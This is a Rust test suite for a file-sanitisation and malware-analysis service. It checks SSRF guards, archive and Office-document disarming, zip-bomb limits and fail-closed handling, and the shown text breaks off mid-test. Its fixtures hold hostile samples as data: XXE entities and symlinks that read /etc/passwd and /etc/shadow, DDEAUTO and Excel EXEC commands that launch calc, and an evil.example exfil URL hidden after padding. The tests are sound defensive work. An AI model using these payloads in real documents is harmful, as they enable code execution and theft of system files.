use std::collections::BTreeMap;
use std::io::{Cursor, Read, Write};
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::Arc;

use chrono::Utc;
use gantry_identify::identify_bytes_with_name;
use gantry_models::{
    ArchiveManifest, ArchiveManifestEntry, CdrOutcome, CdrPolicy, FileInfo, PolicyAction,
    ProcessingResultCode, DEFAULT_CLASSIFICATION,
};
use gantry_services::cdr::{disarm_bytes, protect_bytes, CdrSanitizerService};
use gantry_services::{
    evaluate_rule, is_tlp_red, parse_yara_rules, redact_bytes_dlp, scan_bytes_dlp,
    CapeSandboxService, ClamAvService, DefaultSignatureProvider, DlpPolicy, ExtractService,
    GantryService, MetaDefenderService, NoopListLookup, ScriptDocAnalyzerService, ServiceRequest,
    VirusTotalService,
};
use image::{DynamicImage, ImageFormat, Rgb, RgbImage, Rgba, RgbaImage};
use lopdf::{dictionary, Document, Object, Stream};
use regex::Regex;
use zip::write::SimpleFileOptions;
use zip::{CompressionMethod, ZipArchive, ZipWriter};

fn make_zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut buf = Cursor::new(Vec::new());
    {
        let mut zw = ZipWriter::new(&mut buf);
        let opts = SimpleFileOptions::default().compression_method(CompressionMethod::Deflated);
        for (name, content) in entries {
            zw.start_file(*name, opts).unwrap();
            zw.write_all(content).unwrap();
        }
        zw.finish().unwrap();
    }
    buf.into_inner()
}

fn make_zip_with_symlink(entries: &[(&str, &[u8], bool)]) -> Vec<u8> {
    let mut buf = Cursor::new(Vec::new());
    {
        let mut zw = ZipWriter::new(&mut buf);
        let opts = SimpleFileOptions::default().compression_method(CompressionMethod::Stored);
        for (name, content, is_symlink) in entries {
            if *is_symlink {
                let target = std::str::from_utf8(content).unwrap();
                zw.add_symlink(*name, target, opts).unwrap();
            } else {
                zw.start_file(*name, opts).unwrap();
                zw.write_all(content).unwrap();
            }
        }
        zw.finish().unwrap();
    }
    buf.into_inner()
}

fn make_service_request(file_name: &str, bytes: Vec<u8>, classification: &str) -> ServiceRequest {
    let ident = identify_bytes_with_name(&bytes, Some(file_name));
    let now = Utc::now();
    let file_info = FileInfo {
        sha256: ident.sha256.clone(),
        sha1: ident.sha1,
        md5: ident.md5,
        ssdeep: ident.ssdeep,
        tlsh: None,
        size: ident.size,
        file_type: ident.file_type,
        mime: Some(ident.mime),
        magic: ident.magic,
        entropy: ident.entropy,
        ascii: ident.ascii,
        hex: ident.hex,
        seen_first: now,
        seen_last: now,
        seen_count: 1,
        classification: classification.to_string(),
        expiry_ts: None,
        is_section_image: false,
        is_supplementary: false,
        labels: Vec::new(),
        uri_info: None,
    };
    ServiceRequest {
        sid: "sec-test-001".to_string(),
        sha256: ident.sha256,
        file_name: file_name.to_string(),
        file_bytes: Arc::new(bytes),
        file_info,
        depth: 0,
        max_depth: 3,
        deep_scan: false,
        service_params: BTreeMap::new(),
        temp_data: BTreeMap::new(),
        lists: Arc::new(NoopListLookup),
        signatures: Arc::new(DefaultSignatureProvider),
    }
}

fn make_clean_ooxml_with_doc(doc_xml: &[u8]) -> Vec<u8> {
    let ct = br#"<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
</Types>"#;
    make_zip(&[("[Content_Types].xml", ct), ("word/document.xml", doc_xml)])
}

fn make_real_rgb_img(w: u32, h: u32) -> DynamicImage {
    let mut img = RgbImage::new(w, h);
    for y in 0..h {
        for x in 0..w {
            img.put_pixel(x, y, Rgb([(x * 30) as u8, (y * 40) as u8, 120]));
        }
    }
    DynamicImage::ImageRgb8(img)
}

fn encode_img(img: &DynamicImage, fmt: ImageFormat) -> Vec<u8> {
    let mut cur = Cursor::new(Vec::new());
    match fmt {
        ImageFormat::WebP => {
            let rgba = img.to_rgba8();
            let enc = image::codecs::webp::WebPEncoder::new_lossless(&mut cur);
            enc.encode(
                rgba.as_raw(),
                rgba.width(),
                rgba.height(),
                image::ExtendedColorType::Rgba8,
            )
            .unwrap();
        }
        ImageFormat::Gif => {
            let rgba = img.to_rgba8();
            let mut enc = image::codecs::gif::GifEncoder::new(&mut cur);
            enc.encode_frame(image::Frame::new(rgba)).unwrap();
        }
        _ => {
            img.to_rgb8().write_to(&mut cur, fmt).unwrap();
        }
    }
    cur.into_inner()
}

// ============================================================================
// 1. SSRF & Secret Exfiltration Guard
// ============================================================================

#[tokio::test]
async fn ssrf_redirects_disabled_response_capped_tlp_and_metadata_blocked() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpListener;

    // 1a. TLP engine blocks TLP:AMBER+STRICT, TLP:A+S, TLP:R, RESTRICTED, and unparseable strings
    for blocked in [
        "TLP:AMBER+STRICT",
        "TLP:A+S",
        "TLP:RED",
        "TLP:R",
        "RESTRICTED",
        "",
        "BOGUS_MARKING",
    ] {
        assert!(is_tlp_red(blocked), "expected '{blocked}' to be blocked");
    }
    for allowed in ["TLP:CLEAR", "TLP:C", "TLP:GREEN", "TLP:AMBER"] {
        assert!(!is_tlp_red(allowed), "expected '{allowed}' to be allowed");
    }

    // 1b. Redirect target server must NEVER receive a request when primary returns 302
    let target_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let target_addr = target_listener.local_addr().unwrap();
    let target_hits = Arc::new(AtomicUsize::new(0));
    let target_hits_clone = target_hits.clone();
    tokio::spawn(async move {
        loop {
            let Ok((mut sock, _)) = target_listener.accept().await else {
                break;
            };
            target_hits_clone.fetch_add(1, Ordering::SeqCst);
            let mut b = [0u8; 1024];
            let _ = sock.read(&mut b).await;
            let _ = sock
                .write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\n{}")
                .await;
        }
    });

    let redirect_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let redirect_url = format!("http://{}", redirect_listener.local_addr().unwrap());
    let location = format!("http://{target_addr}/stolen");
    tokio::spawn(async move {
        loop {
            let Ok((mut sock, _)) = redirect_listener.accept().await else {
                break;
            };
            let mut b = [0u8; 2048];
            let _ = sock.read(&mut b).await;
            let resp = format!(
                "HTTP/1.1 302 Found\r\nLocation: {location}\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
            );
            let _ = sock.write_all(resp.as_bytes()).await;
        }
    });

    let md = MetaDefenderService::with_config("secret-api-key", &redirect_url);
    let req_clear = make_service_request("a.bin", b"hello".to_vec(), DEFAULT_CLASSIFICATION);
    let refused = md.execute(&req_clear).await.unwrap_err();
    assert!(refused.to_string().contains("HTTP 302"), "{refused}");
    assert_eq!(
        target_hits.load(Ordering::SeqCst),
        0,
        "HTTP redirects must be disabled so API keys are never forwarded"
    );

    // 1c. Response > 10 MiB is safely rejected without OOM
    let big_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let big_url = format!("http://{}", big_listener.local_addr().unwrap());
    tokio::spawn(async move {
        if let Ok((mut sock, _)) = big_listener.accept().await {
            let mut b = [0u8; 2048];
            let _ = sock.read(&mut b).await;
            let header = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                11 * 1024 * 1024
            );
            let _ = sock.write_all(header.as_bytes()).await;
        }
    });
    let vt_big = VirusTotalService::with_config("vt-key", &big_url);
    let refused = vt_big.execute(&req_clear).await.unwrap_err();
    assert!(refused.to_string().contains("too large"), "{refused}");

    // 1d. Cloud metadata endpoints and non-HTTP schemes rejected by external services
    let md_meta = MetaDefenderService::with_config("k", "http://169.254.169.254");
    assert!(md_meta.execute(&req_clear).await.is_err());
    let vt_gcp = VirusTotalService::with_config("k", "http://metadata.google.internal");
    assert!(vt_gcp.execute(&req_clear).await.is_err());
    let cape_ali = CapeSandboxService::with_config("http://100.100.100.200", None, false);
    assert!(cape_ali.execute(&req_clear).await.is_err());
    let md_file = MetaDefenderService::with_config("k", "file:///etc/passwd");
    assert!(md_file.execute(&req_clear).await.is_err());

    // 1e. TLP:A+S, TLP:R, and unparseable classification block ClamAV outside the private network
    let remote_clam = ClamAvService::with_addr("9.9.9.9:3310");
    for cls in [
        "TLP:AMBER+STRICT",
        "TLP:A+S",
        "TLP:R",
        "RESTRICTED",
        "INVALID",
    ] {
        let req = make_service_request("secret.bin", b"payload".to_vec(), cls);
        let out = remote_clam.execute(&req).await.unwrap();
        assert_eq!(out.sections.len(), 1);
        assert!(out.sections[0].title_text.contains("Blocked"));
    }
}

// ============================================================================
// 2. ZIP/OOXML Polyglot, Prepended Stubs, Fail-Closed disarm_bytes, Accepts
// ============================================================================

#[test]
fn zip_ooxml_polyglots_prepended_stubs_accepts_and_fail_closed_disarm_bytes() {
    let policy = CdrPolicy::preset_default();

    // 2a. Accepts regexes cover archive/apk and archive/jar
    let cdr_re = Regex::new(&CdrSanitizerService::new().spec().accepts).unwrap();
    assert!(cdr_re.is_match("archive/apk"));
    assert!(cdr_re.is_match("archive/jar"));
    let sdoc_re = Regex::new(&ScriptDocAnalyzerService::new().spec().accepts).unwrap();
    assert!(sdoc_re.is_match("archive/apk"));
    assert!(sdoc_re.is_match("archive/jar"));

    // 2b. OOXML disguised as archive/apk and archive/jar is still caught by ooxml-cdr
    let mut dirty_doc = make_zip(&[
        (
            "[Content_Types].xml",
            br#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/></Types>"#,
        ),
        ("word/document.xml", b"<w:document><w:body/></w:document>"),
        ("word/vbaProject.bin", b"FAKE_VBA"),
    ]);
    for fake_type in ["archive/apk", "archive/jar"] {
        let (rep, out) = protect_bytes(&dirty_doc, fake_type, "disguised.apk", &policy);
        assert_eq!(rep.engine, "ooxml-cdr");
        assert_eq!(rep.outcome, CdrOutcome::Sanitised);
        let z_bytes = out.unwrap();
        let mut z = ZipArchive::new(Cursor::new(&z_bytes)).unwrap();
        assert!(z.by_name("word/vbaProject.bin").is_err());
    }

    // 2c. Prepended stub before OOXML ZIP (SFX/polyglot) detected via EOCD, stub & macros stripped
    let mut stubbed_ooxml = b"#!/bin/sh\necho pwned\nexit 0\n".to_vec();
    stubbed_ooxml.append(&mut dirty_doc);
    let (rep_stub, out_stub) = protect_bytes(&stubbed_ooxml, "unknown", "poly.bin", &policy);
    assert_eq!(rep_stub.engine, "ooxml-cdr");
    assert_eq!(rep_stub.outcome, CdrOutcome::Sanitised);
    let clean_stub = out_stub.unwrap();
    assert!(
        clean_stub.starts_with(b"PK\x03\x04"),
        "prepended stub must be stripped from rebuilt OOXML"
    );

    // 2d. Prepended stub before regular ZIP detected via EOCD and stub stripped
    let clean_zip = make_zip(&[("readme.txt", b"hello")]);
    let mut stubbed_zip = b"MZ_FAKE_SFX_STUB_PREFIX".to_vec();
    stubbed_zip.extend_from_slice(&clean_zip);
    let (rep_zstub, out_zstub) = protect_bytes(&stubbed_zip, "unknown", "sfx.bin", &policy);
    assert_eq!(rep_zstub.engine, "archive-cdr");
    assert_eq!(rep_zstub.outcome, CdrOutcome::Sanitised);
    assert!(out_zstub.unwrap().starts_with(b"PK\x03\x04"));

    // 2e. disarm_bytes NEVER returns original bytes when Disallowed
    let encrypted_pdf = b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n\
2 0 obj\n<< /Type /Pages /Count 0 /Kids [] >>\nendobj\n\
3 0 obj\n<< /Filter /Standard /V 2 /R 3 /Length 128 >>\nendobj\n\
trailer\n<< /Root 1 0 R /Encrypt 3 0 R >>\n%%EOF";
    let rep_disarm = disarm_bytes(encrypted_pdf, "document/pdf", "secret.pdf");
    assert!(rep_disarm.supported);
    assert!(!rep_disarm.modified);
    assert!(rep_disarm.disallowed);
    assert!(
        rep_disarm.sanitized_bytes.is_empty(),
        "disarm_bytes must return empty bytes when Disallowed"
    );
    assert_eq!(rep_disarm.sanitized_size, 0);
}

// ============================================================================
// 3. Archive & OOXML Encrypted/Corrupt Fail-Closed, Symlinks, Ratio, Execs, Manifest
// ============================================================================

fn mark_zip_entry_encrypted(zip_bytes: &mut [u8]) {
    // Set bit 0 (encrypted) in both local file header (offset 6) and central directory header (offset +8)
    assert!(zip_bytes.starts_with(b"PK\x03\x04"));
    zip_bytes[6] |= 0x01;
    if let Some(cd_pos) = zip_bytes.windows(4).position(|w| w == b"PK\x01\x02") {
        zip_bytes[cd_pos + 8] |= 0x01;
    }
}

fn corrupt_zip_crc(zip_bytes: &mut [u8]) {
    // Flip a byte in the CRC32 field of local header (offset 14) and central directory (cd + 16)
    zip_bytes[14] ^= 0xFF;
    if let Some(cd_pos) = zip_bytes.windows(4).position(|w| w == b"PK\x01\x02") {
        zip_bytes[cd_pos + 16] ^= 0xFF;
    }
}

#[tokio::test]
async fn archive_and_ooxml_encrypted_corrupt_symlink_exec_dedup_and_manifest() {
    let policy = CdrPolicy::preset_default();

    // 3a. Encrypted ZIP fails closed with EncryptedArchive (12)
    let mut enc_zip = make_zip(&[("secret.txt", b"classified")]);
    mark_zip_entry_encrypted(&mut enc_zip);
    let (rep_ez, bytes_ez) = protect_bytes(&enc_zip, "archive/zip", "enc.zip", &policy);
    assert_eq!(rep_ez.outcome, CdrOutcome::Disallowed);
    assert_eq!(
        rep_ez.result_code,
        ProcessingResultCode::EncryptedArchive.code()
    );
    assert!(bytes_ez.is_none());

    // 3b. Encrypted OOXML fails closed with PasswordProtectedDocument (15)
    let mut enc_docx = make_clean_ooxml_with_doc(b"<w:document><w:body/></w:document>");
    // Mark second entry (word/document.xml) as encrypted
    let second_lfh = enc_docx[4..]
        .windows(4)
        .position(|w| w == b"PK\x03\x04")
        .unwrap()
        + 4;
    enc_docx[second_lfh + 6] |= 0x01;
    let first_cd = enc_docx
        .windows(4)
        .position(|w| w == b"PK\x01\x02")
        .unwrap();
    let second_cd = enc_docx[first_cd + 4..]
        .windows(4)
        .position(|w| w == b"PK\x01\x02")
        .unwrap()
        + first_cd
        + 4;
    enc_docx[second_cd + 8] |= 0x01;
    let (rep_ed, bytes_ed) = protect_bytes(&enc_docx, "document/office/word", "enc.docx", &policy);
    assert_eq!(rep_ed.outcome, CdrOutcome::Disallowed);
    assert_eq!(
        rep_ed.result_code,
        ProcessingResultCode::PasswordProtectedDocument.code()
    );
    assert!(bytes_ed.is_none());

    // 3c. Corrupt CRC entry in ZIP and OOXML fails closed with Rejected (55) — never silently skipped
    let mut corrupt_zip = make_zip(&[("data.txt", b"corruptible payload content")]);
    corrupt_zip_crc(&mut corrupt_zip);
    let (rep_cz, bytes_cz) = protect_bytes(&corrupt_zip, "archive/zip", "bad.zip", &policy);
    assert_eq!(rep_cz.outcome, CdrOutcome::Disallowed);
    assert_eq!(rep_cz.result_code, ProcessingResultCode::Rejected.code());
    assert!(bytes_cz.is_none());

    let mut corrupt_ooxml = make_clean_ooxml_with_doc(b"<w:document><w:body/></w:document>");
    corrupt_zip_crc(&mut corrupt_ooxml);
    let (rep_co, bytes_co) =
        protect_bytes(&corrupt_ooxml, "document/office/word", "bad.docx", &policy);
    assert_eq!(rep_co.outcome, CdrOutcome::Disallowed);
    assert_eq!(rep_co.result_code, ProcessingResultCode::Rejected.code());
    assert!(bytes_co.is_none());

    // 3d. Unix symlinks stripped in archive-cdr default, disallowed in strict, stripped in ooxml-cdr, skipped+flagged in ExtractService
    let sym_zip = make_zip_with_symlink(&[
        ("link_etc", b"/etc/passwd", true),
        ("hello.txt", b"safe text", false),
    ]);
    let (rep_sym_def, out_sym_def) = protect_bytes(&sym_zip, "archive/zip", "sym.zip", &policy);
    assert_eq!(rep_sym_def.outcome, CdrOutcome::Sanitised);
    let mut z_sym = ZipArchive::new(Cursor::new(out_sym_def.unwrap())).unwrap();
    assert!(z_sym.by_name("link_etc").is_err());
    assert!(z_sym.by_name("hello.txt").is_ok());

    let (rep_sym_strict, out_sym_strict) = protect_bytes(
        &sym_zip,
        "archive/zip",
        "sym.zip",
        &CdrPolicy::preset_strict(),
    );
    assert_eq!(rep_sym_strict.outcome, CdrOutcome::Disallowed);
    assert!(out_sym_strict.is_none());

    // ExtractService skips and flags symlink
    let ext_req = make_service_request("sym.zip", sym_zip, DEFAULT_CLASSIFICATION);
    let ext_out = ExtractService::new().execute(&ext_req).await.unwrap();
    assert_eq!(ext_out.extracted.len(), 1);
    assert_eq!(ext_out.extracted[0].name, "hello.txt");
    assert!(ext_out.sections[0].tags.contains_key("file.name.anomaly"));

    // OOXML symlink stripped on default, disallowed on strict
    let sym_ooxml = make_zip_with_symlink(&[
        (
            "[Content_Types].xml",
            br#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>"#,
            false,
        ),
        ("word/document.xml", b"<w:document/>", false),
        ("word/evil_link", b"/etc/shadow", true),
    ]);
    let (rep_osym, out_osym) =
        protect_bytes(&sym_ooxml, "document/office/word", "sym.docx", &policy);
    assert_eq!(rep_osym.outcome, CdrOutcome::Sanitised);
    let mut z_osym = ZipArchive::new(Cursor::new(out_osym.unwrap())).unwrap();
    assert!(z_osym.by_name("word/evil_link").is_err());

    let (rep_osym_s, _) = protect_bytes(
        &sym_ooxml,
        "document/office/word",
        "sym.docx",
        &CdrPolicy::preset_strict(),
    );
    assert_eq!(rep_osym_s.outcome, CdrOutcome::Disallowed);

    // 3e. Expanded executable extensions (.js, .wsf, .chm, .iso, .sh, .url, .xll) stripped
    let exec_zip = make_zip(&[
        ("payload.js", b"WScript.Echo(1)"),
        ("script.wsf", b"<job/>"),
        ("help.chm", b"ITSF"),
        ("disk.iso", b"CD001"),
        ("run.sh", b"#!/bin/sh\nid"),
        ("shortcut.url", b"[InternetShortcut]\nURL=http://evil"),
        ("addin.xll", b"MZ"),
        ("readme.txt", b"ok"),
    ]);
    let (rep_exec, out_exec) = protect_bytes(&exec_zip, "archive/zip", "execs.zip", &policy);
    assert_eq!(rep_exec.outcome, CdrOutcome::Sanitised);
    let mut z_exec = ZipArchive::new(Cursor::new(out_exec.unwrap())).unwrap();
    for stripped in [
        "payload.js",
        "script.wsf",
        "help.chm",
        "disk.iso",
        "run.sh",
        "shortcut.url",
        "addin.xll",
    ] {
        assert!(
            z_exec.by_name(stripped).is_err(),
            "{stripped} must be stripped from archive"
        );
    }

    // 3f. Deduplicate renamed sanitized members (`report.docx` + `report.docm`)
    let clean_docx = make_clean_ooxml_with_doc(
        b"<w:document><w:body><w:p><w:r><w:t>A</w:t></w:r></w:p></w:body></w:document>",
    );
    let dirty_docm = make_zip(&[
        (
            "[Content_Types].xml",
            br#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/></Types>"#,
        ),
        ("word/document.xml", b"<w:document><w:body><w:p><w:r><w:t>B</w:t></w:r></w:p></w:body></w:document>"),
        ("word/vbaProject.bin", b"VBA"),
    ]);
    let dup_zip = make_zip(&[("report.docx", &clean_docx), ("report.docm", &dirty_docm)]);
    let (rep_dup, out_dup) = protect_bytes(&dup_zip, "archive/zip", "dup.zip", &policy);
    assert_eq!(rep_dup.outcome, CdrOutcome::Sanitised);
    let mut z_dup = ZipArchive::new(Cursor::new(out_dup.unwrap())).unwrap();
    let mut names = Vec::new();
    for i in 0..z_dup.len() {
        names.push(z_dup.by_index(i).unwrap().name().unwrap().to_string());
    }
    assert!(names.contains(&"report.docx".to_string()));
    assert!(names.contains(&"report (1).docx".to_string()));
    let unique: std::collections::BTreeSet<_> = names.iter().collect();
    assert_eq!(
        unique.len(),
        names.len(),
        "rebuilt ZIP must have unique entry names"
    );

    // 3g. Attacker-forged manifest.json is not blindly trusted
    let forged_manifest = ArchiveManifest {
        rebuilt: vec![ArchiveManifestEntry {
            filename: "phantom.txt".to_string(),
            original_filename: "phantom.txt".to_string(),
            outcome: CdrOutcome::Clean,
            reason: None,
        }],
        failed: Vec::new(),
    };
    let forged_zip = make_zip(&[
        (
            "manifest.json",
            &serde_json::to_vec(&forged_manifest).unwrap(),
        ),
        ("real.txt", b"actual member"),
    ]);
    let (rep_forged, out_forged) = protect_bytes(&forged_zip, "archive/zip", "forged.zip", &policy);
    assert_eq!(rep_forged.outcome, CdrOutcome::Sanitised);
    let mut z_forged = ZipArchive::new(Cursor::new(out_forged.unwrap())).unwrap();
    let mut m_bytes = Vec::new();
    z_forged
        .by_name("manifest.json")
        .unwrap()
        .read_to_end(&mut m_bytes)
        .unwrap();
    let real_manifest: ArchiveManifest = serde_json::from_slice(&m_bytes).unwrap();
    assert!(real_manifest
        .rebuilt
        .iter()
        .any(|e| e.filename == "real.txt"));
    assert!(!real_manifest
        .rebuilt
        .iter()
        .any(|e| e.filename == "phantom.txt"));

    // 3h. Post-read expansion ratio catches high-compression zip bomb even if declared size is bypassed
    let zeros = vec![0u8; 20 * 1024 * 1024];
    let bomb_zip = make_zip(&[("zeros.bin", &zeros)]);
    let (rep_bomb, out_bomb) = protect_bytes(&bomb_zip, "archive/zip", "bomb.zip", &policy);
    assert_eq!(rep_bomb.outcome, CdrOutcome::Disallowed);
    assert_eq!(
        rep_bomb.result_code,
        ProcessingResultCode::ExceededArchiveExpansionFactor.code()
    );
    assert!(out_bomb.is_none());
}

// ============================================================================
// 4. OOXML Deep Hardening
// ============================================================================

#[test]
fn ooxml_backslash_quickxml_utf16_xxe_malformed_split_instr_excel_and_customxml() {
    let policy = CdrPolicy::preset_default();

    // 4a. Backslash path normalization (`word/activeX\activeX1.xml`, `word/sub\vbaProject.bin`)
    let bs_doc = make_zip(&[
        (
            "[Content_Types].xml",
            br#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/></Types>"#,
        ),
        ("word/document.xml", b"<w:document><w:body/></w:document>"),
        (r"word/activeX\activeX1.xml", b"<ocx/>"),
        (r"word/sub\vbaProject.bin", b"VBA_PAYLOAD"),
    ]);
    let (rep_bs, out_bs) = protect_bytes(&bs_doc, "document/office/word", "bs.docx", &policy);
    assert_eq!(rep_bs.outcome, CdrOutcome::Sanitised);
    assert!(rep_bs
        .sanitisation_items
        .iter()
        .any(|i| i.code == "OOXML-ACTIVEX"));
    assert!(rep_bs
        .sanitisation_items
        .iter()
        .any(|i| i.code == "OOXML-VBA"));
    let mut z_bs = ZipArchive::new(Cursor::new(out_bs.unwrap())).unwrap();
    for i in 0..z_bs.len() {
        let n = z_bs.by_index(i).unwrap().name().unwrap().to_string();
        assert!(!n.contains("activeX"), "activeX leaked: {n}");
        assert!(!n.contains("vbaProject"), "vbaProject leaked: {n}");
    }
    let mut ct_bs = String::new();
    z_bs.by_name("[Content_Types].xml")
        .unwrap()
        .read_to_string(&mut ct_bs)
        .unwrap();
    assert!(
        !ct_bs.contains("vbaProject"),
        "<Default> macro content type must be stripped"
    );

    // 4b. Quick-XML .rels with whitespace around `=`, entity-escaped TargetMode, and `>` inside attr
    let tricky_rels = br#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE Relationships [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles" Target="styles.xml"/>
  <Relationship Id="rId2" Target = "https://evil.example/a&gt;b.dotm" TargetMode = "&#69;xternal" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate"/>
</Relationships>"#;
    let rels_doc = make_zip(&[
        (
            "[Content_Types].xml",
            br#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>"#,
        ),
        ("word/document.xml", b"<w:document><w:body/></w:document>"),
        ("word/_rels/document.xml.rels", tricky_rels),
    ]);
    let (rep_rels, out_rels) = protect_bytes(&rels_doc, "document/office/word", "r.docx", &policy);
    assert_eq!(rep_rels.outcome, CdrOutcome::Sanitised);
    assert!(rep_rels
        .sanitisation_items
        .iter()
        .any(|i| i.code == "OOXML-EXTREL"));
    assert!(rep_rels.remedy_items.iter().any(|i| i.code == "OOXML-XXE"));
    let mut z_r = ZipArchive::new(Cursor::new(out_rels.unwrap())).unwrap();
    let mut rels_out = String::new();
    z_r.by_name("word/_rels/document.xml.rels")
        .unwrap()
        .read_to_string(&mut rels_out)
        .unwrap();
    assert!(!rels_out.contains("evil.example"));
    assert!(!rels_out.contains("DOCTYPE"));
    assert!(rels_out.contains("styles.xml"));

    // 4c. UTF-16LE BOM word/document.xml transcoded and sanitized
    let utf16_src = "<?xml version=\"1.0\" encoding=\"UTF-16\"?><w:document xmlns:w=\"http://schemas.openxmlformats.org/wordprocessingml/2006/main\"><w:body><w:p><w:r><w:t>KeepMe</w:t></w:r></w:p><w:fldSimple w:instr=\"&#68;DEAUTO cmd /c calc\"/></w:body></w:document>";
    let mut utf16_le = vec![0xFFu8, 0xFEu8];
    for u in utf16_src.encode_utf16() {
        utf16_le.extend_from_slice(&u.to_le_bytes());
    }
    let utf16_doc = make_clean_ooxml_with_doc(&utf16_le);
    let (rep_u16, out_u16) = protect_bytes(&utf16_doc, "document/office/word", "u16.docx", &policy);
    assert_eq!(rep_u16.outcome, CdrOutcome::Sanitised);
    assert!(rep_u16
        .sanitisation_items
        .iter()
        .any(|i| i.code == "OOXML-DDE"));
    let mut z_u16 = ZipArchive::new(Cursor::new(out_u16.unwrap())).unwrap();
    let mut doc_u16 = String::new();
    z_u16
        .by_name("word/document.xml")
        .unwrap()
        .read_to_string(&mut doc_u16)
        .unwrap();
    assert!(doc_u16.contains("KeepMe"));
    assert!(!doc_u16.contains("DEAUTO"));

    // 4d. Malformed XML fails closed (Disallowed, Rejected) — never returns unsanitized XML
    let bad_xml_doc =
        make_clean_ooxml_with_doc(b"<w:document><w:body><ddeLink/></w:wrong></w:document>");
    let (rep_badxml, out_badxml) = protect_bytes(
        &bad_xml_doc,
        "document/office/word",
        "malformed.docx",
        &policy,
    );
    assert_eq!(rep_badxml.outcome, CdrOutcome::Disallowed);
    assert_eq!(
        rep_badxml.result_code,
        ProcessingResultCode::Rejected.code()
    );
    assert!(out_badxml.is_none());

    // 4e. Split <w:instrText> across <w:fldChar begin..end> catches DDEAUTO even with field_codes=Allow
    let split_dde = br#"<?xml version="1.0"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body><w:p>
    <w:r><w:fldChar w:fldCharType="begin"/></w:r>
    <w:r><w:instrText>DD</w:instrText></w:r>
    <w:r><w:instrText>EAUTO cmd.exe /c calc</w:instrText></w:r>
    <w:r><w:fldChar w:fldCharType="end"/></w:r>
  </w:p></w:body>
</w:document>"#;
    let split_doc = make_clean_ooxml_with_doc(split_dde);
    let mut allow_fields_pol = CdrPolicy::preset_default();
    allow_fields_pol.ooxml.field_codes = PolicyAction::Allow;
    allow_fields_pol.ooxml.dde_connections = PolicyAction::Disallow;
    let (rep_split, out_split) = protect_bytes(
        &split_doc,
        "document/office/word",
        "split.docx",
        &allow_fields_pol,
    );
    assert_eq!(rep_split.outcome, CdrOutcome::Disallowed);
    assert!(rep_split.issue_items.iter().any(|i| i.code == "OOXML-DDE"));
    assert!(out_split.is_none());

    // 4f. Expanded Excel formulas (whitespace before `(`, HYPERLINK, RTD, FILTERXML, EXEC, definedName)
    let xlsx = make_zip(&[
        (
            "[Content_Types].xml",
            br#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>"#,
        ),
        (
            "xl/workbook.xml",
            br#"<?xml version="1.0"?><workbook><definedNames><definedName name="Auto_Open">EXEC ("calc.exe")</definedName><definedName name="SafeName">Sheet1!$A$1</definedName></definedNames></workbook>"#,
        ),
        (
            "xl/worksheets/sheet1.xml",
            br#"<?xml version="1.0"?><worksheet><sheetData><row><c><f>HYPERLINK ("https://evil.test","click")</f></c><c><f>RTD("prog","","cmd")</f></c><c><f>SUM(A1:A2)</f></c></row></sheetData></worksheet>"#,
        ),
    ]);
    let (rep_xl, out_xl) = protect_bytes(&xlsx, "document/office/excel", "book.xlsx", &policy);
    assert_eq!(rep_xl.outcome, CdrOutcome::Sanitised);
    assert!(rep_xl
        .sanitisation_items
        .iter()
        .any(|i| i.code == "OOXML-DDE"));
    assert!(rep_xl
        .sanitisation_items
        .iter()
        .any(|i| i.code == "OOXML-EXTLINK"));
    let mut z_xl = ZipArchive::new(Cursor::new(out_xl.unwrap())).unwrap();
    let mut wb = String::new();
    z_xl.by_name("xl/workbook.xml")
        .unwrap()
        .read_to_string(&mut wb)
        .unwrap();
    assert!(!wb.contains("EXEC"));
    assert!(wb.contains("SafeName"));
    let mut sh = String::new();
    z_xl.by_name("xl/worksheets/sheet1.xml")
        .unwrap()
        .read_to_string(&mut sh)
        .unwrap();
    assert!(!sh.contains("HYPERLINK"));
    assert!(!sh.contains("RTD"));
    assert!(sh.contains("SUM(A1:A2)"));

    // 4g. customXml payload past 64 KiB is detected and stripped
    let mut big_custom = vec![b' '; 70_000];
    big_custom.extend_from_slice(b"<root>https://evil.example/exfil</root>");
    let custom_doc = make_zip(&[
        (
            "[Content_Types].xml",
            br#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>"#,
        ),
        ("word/document.xml", b"<w:document><w:body/></w:document>"),
        ("customXml/item1.xml", &big_custom),
    ]);
    let (rep_cx, out_cx) = protect_bytes(&custom_doc, "document/office/word", "cx.docx", &policy);
    assert_eq!(rep_cx.outcome, CdrOutcome::Sanitised);
